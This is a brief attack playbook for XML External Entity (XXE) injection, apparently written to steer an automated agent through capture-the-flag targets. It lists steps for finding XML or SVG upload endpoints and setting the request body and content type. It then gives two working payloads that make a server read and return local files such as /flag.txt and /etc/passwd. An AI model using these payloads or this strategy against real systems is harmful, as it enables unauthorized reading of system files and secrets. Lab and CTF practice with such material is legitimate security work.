# Attack Guide: XXE (XML External Entity)
Tags: xxe, xml external entity, xml injection, svg upload

## Strategy
1. Find XML or SVG upload or any endpoint that parses XML.
2. Set raw_body to an XML payload that defines an external entity referencing a local file.
3. Set content_type to "text/xml" or "application/xml" (or "image/svg+xml" for SVG).
4. Reference the entity in the XML body so the server reads and returns the file content.
5. Target /flag.txt, /etc/passwd to confirm, then /app/flag.txt or /root/flag.txt.

## Payloads
- Basic XXE:
  <?xml version="1.0"?><!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///flag.txt">]><root>&xxe;</root>
- SVG XXE:
  <?xml version="1.0"?><!DOCTYPE svg [<!ENTITY xxe SYSTEM "file:///etc/passwd">]><svg>&xxe;</svg>
